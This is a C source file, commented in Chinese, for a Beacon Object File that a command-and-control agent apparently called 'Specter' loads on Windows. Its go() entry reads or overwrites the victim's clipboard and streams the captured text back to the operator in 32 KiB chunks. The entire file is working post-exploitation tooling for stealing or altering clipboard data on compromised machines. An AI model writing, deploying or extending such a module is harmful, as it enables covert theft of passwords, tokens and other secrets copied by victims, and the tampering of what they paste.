/*
 * clipboard.c —— 2610 剪贴板 BOF（仅 Windows / Specter 加载）
 *
 * 为什么要有这支 BOF：2600 / 2610 / 2510 这类「一次性拿结果」的命令搬进 BOF 后，
 * agent 主循环只负责收发，具体平台 API 放进可替换的 .o 里，改功能不用重编 agent。
 *
 * 入口：void go(char *args, int len)
 *   入参（与 2610 原生请求完全一致，大端）：
 *     [op u8][len u32 BE][utf8 文本]
 *     op = 0 读取；op = 1 写入
 *   出参（与 2610 原生响应完全一致，大端）：
 *     [status u8][len u32 BE][utf8 文本]
 *     status = 0 成功 / 2 文本过大 / 3 失败
 *     （status = 1 是 Linux 的「平台不支持」，Windows 上不会出现）
 *
 * 为什么参数直接复用 2610 请求字节：core 侧只要把 encode_request 的产物塞进
 * params memfile，不需要再写一套 BOF 专用参数编解码；出参同理，重组后直接进
 * 2610 的 decode_response，落库路径与原生命令完全一致。
 *
 * 阻塞说明：打开剪贴板可能被别的进程短暂占用，所以带有限次数重试；
 * 每轮都查 SlJobStopRequested()，操作员点停止能马上退出。
 *
 * 输出走 SlEmitChunk，把响应切成 32 KiB 片；core 侧 BofChunkTracker 按
 * (agent, request, kind=2610) 重组后交给 2610 的解码器落库。
 *
 * 注意：这里刻意不用 malloc / memcpy / wcslen 等 CRT 函数。BOF 加载器只会
 * 从 ntdll / kernel32 / user32 等系统 DLL 解析导入，msvcrt 不在列表里，
 * 用了 CRT 函数会变成 missing symbol。内存一律 GlobalAlloc，拷贝手写循环。
 */

#include <windows.h>
#include <stdint.h>

/* 本项目桥接导出，由 Specter 的 coffeeldr 按 __imp_ 前缀解析。
 * len 用 uintptr_t 与 Rust 侧 usize 对齐（见 beacon_api.rs 的 sl_emit_chunk）。 */
__declspec(dllimport) int32_t SlEmitChunk(uint32_t kind, uint32_t seq, uint32_t total,
                                          const void *buf, uintptr_t len);
__declspec(dllimport) int32_t SlJobStopRequested(void);

/* 单次剪贴板文本硬上限，单位字节；与 common/src/clipboard/codec.rs 的 256 KiB 一致。 */
#define CLIPBOARD_MAX_BYTES (256u * 1024u)

/* 固定头长度：tag u8 + 长度 u32。 */
#define CLIPBOARD_HEADER_LEN 5u

/* 单条回调承载的响应字节数；切小避免一次性塞大包堵住传输循环。 */
#define CLIPBOARD_CHUNK_BYTES (32u * 1024u)

/* 分片种类 = 2610 命令号，core 侧按这个值路由到剪贴板解码器。 */
#define CLIPBOARD_CHUNK_KIND 2610u

/* 打开剪贴板最多重试次数与间隔：20 × 10 ms ≈ 200 ms，覆盖常见的瞬时占用。 */
#define CLIPBOARD_OPEN_RETRIES 20
#define CLIPBOARD_RETRY_SLEEP_MS 10

/* 与 2610 响应状态码一一对应。 */
#define CLIPBOARD_STATUS_OK 0u
#define CLIPBOARD_STATUS_TOO_LARGE 2u
#define CLIPBOARD_STATUS_FAILED 3u

/* 与 2610 请求操作码一一对应。 */
#define CLIPBOARD_OP_GET 0u
#define CLIPBOARD_OP_SET 1u

static size_t text_len_of(const char *text)
{
    size_t n = 0;
    while (text[n] != '\0') {
        n++;
    }
    return n;
}

static uint32_t read_be_u32(const unsigned char *p)
{
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) | ((uint32_t)p[2] << 8) | (uint32_t)p[3];
}

static void write_be_u32(unsigned char *p, uint32_t value)
{
    p[0] = (unsigned char)(value >> 24);
    p[1] = (unsigned char)(value >> 16);
    p[2] = (unsigned char)(value >> 8);
    p[3] = (unsigned char)value;
}

static void copy_bytes(unsigned char *dst, const unsigned char *src, size_t n)
{
    for (size_t i = 0; i < n; i++) {
        dst[i] = src[i];
    }
}

/* 把一段字节按 32 KiB 切片经 SlEmitChunk 送回 agent。
 * 中途被要求停止时直接放弃剩余片；core 侧 30 秒收不齐会丢弃该请求。 */
static void emit_bytes(const unsigned char *buf, size_t total_len)
{
    size_t chunk = (size_t)CLIPBOARD_CHUNK_BYTES;
    uint32_t total = (uint32_t)((total_len + chunk - 1) / chunk);
    if (total == 0) {
        /* 空响应也要发 1 片，否则 core 永远等不到 total。 */
        total = 1;
    }
    for (uint32_t seq = 0; seq < total; seq++) {
        if (SlJobStopRequested() != 0) {
            return;
        }
        size_t offset = (size_t)seq * chunk;
        size_t remain = total_len > offset ? total_len - offset : 0;
        size_t piece = remain > chunk ? chunk : remain;
        if (SlEmitChunk(CLIPBOARD_CHUNK_KIND, seq, total, buf + offset, (uintptr_t)piece) != 0) {
            return;
        }
    }
}

/* 构造 [status][len BE][text] 并发送。 */
static void emit_status(unsigned char status, const char *text, size_t text_len)
{
    unsigned char header[CLIPBOARD_HEADER_LEN];
    header[0] = status;
    write_be_u32(header + 1, (uint32_t)text_len);

    if (text_len == 0) {
        emit_bytes(header, (size_t)CLIPBOARD_HEADER_LEN);
        return;
    }

    size_t total_len = (size_t)CLIPBOARD_HEADER_LEN + text_len;
    unsigned char *buf = (unsigned char *)GlobalAlloc(GMEM_FIXED, total_len);
    if (buf == NULL) {
        /* 连响应都分配不出来：退回空正文，至少把状态送到。 */
        write_be_u32(header + 1, 0);
        emit_bytes(header, (size_t)CLIPBOARD_HEADER_LEN);
        return;
    }
    copy_bytes(buf, header, (size_t)CLIPBOARD_HEADER_LEN);
    copy_bytes(buf + CLIPBOARD_HEADER_LEN, (const unsigned char *)text, text_len);
    emit_bytes(buf, total_len);
    GlobalFree(buf);
}

static void emit_failure(const char *reason)
{
    emit_status(CLIPBOARD_STATUS_FAILED, reason, text_len_of(reason));
}

/* 打开剪贴板；被占用时短暂重试，操作员要求停止则立即放弃。 */
static int open_clipboard_with_retry(void)
{
    for (int attempt = 0; attempt < CLIPBOARD_OPEN_RETRIES; attempt++) {
        if (SlJobStopRequested() != 0) {
            return 0;
        }
        if (OpenClipboard(NULL)) {
            return 1;
        }
        Sleep((DWORD)CLIPBOARD_RETRY_SLEEP_MS);
    }
    return 0;
}

static void do_get(void)
{
    if (!open_clipboard_with_retry()) {
        emit_failure("无法打开剪贴板（可能被其他程序占用）");
        return;
    }

    HANDLE handle = GetClipboardData(CF_UNICODETEXT);
    if (handle == NULL) {
        CloseClipboard();
        emit_failure("剪贴板里没有文本");
        return;
    }

    wchar_t *wide = (wchar_t *)GlobalLock(handle);
    if (wide == NULL) {
        CloseClipboard();
        emit_failure("无法锁定剪贴板数据");
        return;
    }

    /* 先数到 NUL。上限按 256K 个 UTF-16 字符算：UTF-8 长度只会更长，
     * 到这里还没结束就一定超过 256 KiB，直接判过大。 */
    size_t wide_len = 0;
    int over_limit = 0;
    while (wide[wide_len] != 0) {
        if (wide_len >= (size_t)CLIPBOARD_MAX_BYTES) {
            over_limit = 1;
            break;
        }
        wide_len++;
    }

    if (over_limit) {
        GlobalUnlock(handle);
        CloseClipboard();
        emit_status(CLIPBOARD_STATUS_TOO_LARGE, "", 0);
        return;
    }

    /* 两段式转换：先问需要多少字节，再按实际大小分配，避免猜缓冲区。 */
    int needed = 0;
    if (wide_len > 0) {
        needed = WideCharToMultiByte(CP_UTF8, 0, wide, (int)wide_len, NULL, 0, NULL, NULL);
        if (needed <= 0) {
            GlobalUnlock(handle);
            CloseClipboard();
            emit_failure("剪贴板文本转换失败");
            return;
        }
        if ((size_t)needed > (size_t)CLIPBOARD_MAX_BYTES) {
            GlobalUnlock(handle);
            CloseClipboard();
            emit_status(CLIPBOARD_STATUS_TOO_LARGE, "", 0);
            return;
        }
    }

    char *utf8 = (char *)GlobalAlloc(GMEM_FIXED, (size_t)needed + 1);
    if (utf8 == NULL) {
        GlobalUnlock(handle);
        CloseClipboard();
        emit_failure("分配输出缓冲区失败");
        return;
    }

    if (needed > 0) {
        WideCharToMultiByte(CP_UTF8, 0, wide, (int)wide_len, utf8, needed, NULL, NULL);
    }
    utf8[needed] = '\0';

    GlobalUnlock(handle);
    CloseClipboard();

    emit_status(CLIPBOARD_STATUS_OK, utf8, (size_t)needed);
    GlobalFree(utf8);
}

static void do_set(const char *text, size_t text_len)
{
    int wide_len = 0;
    if (text_len > 0) {
        wide_len = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, text, (int)text_len, NULL, 0);
        if (wide_len <= 0) {
            emit_failure("要写入的文本不是合法 UTF-8");
            return;
        }
    }

    if (!open_clipboard_with_retry()) {
        emit_failure("无法打开剪贴板（可能被其他程序占用）");
        return;
    }

    SIZE_T bytes = ((SIZE_T)wide_len + 1) * sizeof(wchar_t);
    HGLOBAL mem = GlobalAlloc(GMEM_MOVEABLE, bytes);
    if (mem == NULL) {
        CloseClipboard();
        emit_failure("分配剪贴板内存失败");
        return;
    }

    wchar_t *wide = (wchar_t *)GlobalLock(mem);
    if (wide == NULL) {
        GlobalFree(mem);
        CloseClipboard();
        emit_failure("无法锁定临时内存");
        return;
    }

    if (wide_len > 0) {
        MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, text, (int)text_len, wide, wide_len);
    }
    wide[wide_len] = 0;
    GlobalUnlock(mem);

    if (!EmptyClipboard()) {
        GlobalFree(mem);
        CloseClipboard();
        emit_failure("清空剪贴板失败");
        return;
    }

    if (SetClipboardData(CF_UNICODETEXT, mem) == NULL) {
        GlobalFree(mem);
        CloseClipboard();
        emit_failure("写入剪贴板失败");
        return;
    }

    /* 成功后内存所有权归系统，不能再 GlobalFree。 */
    CloseClipboard();
    emit_status(CLIPBOARD_STATUS_OK, "", 0);
}

void go(char *args, int len)
{
    if (args == NULL || len < (int)CLIPBOARD_HEADER_LEN) {
        emit_failure("参数长度不足");
        return;
    }

    unsigned char op = (unsigned char)args[0];
    uint32_t declared = read_be_u32((const unsigned char *)args + 1);
    size_t payload_len = (size_t)len - (size_t)CLIPBOARD_HEADER_LEN;

    if ((size_t)declared != payload_len) {
        emit_failure("参数长度与实际不符");
        return;
    }
    if ((size_t)declared > (size_t)CLIPBOARD_MAX_BYTES) {
        emit_status(CLIPBOARD_STATUS_TOO_LARGE, "", 0);
        return;
    }

    const char *payload = args + CLIPBOARD_HEADER_LEN;

    if (op == CLIPBOARD_OP_GET) {
        if (declared != 0) {
            emit_failure("读取请求不应携带文本");
            return;
        }
        do_get();
        return;
    }
    if (op == CLIPBOARD_OP_SET) {
        do_set(payload, payload_len);
        return;
    }

    emit_failure("未知操作码");
}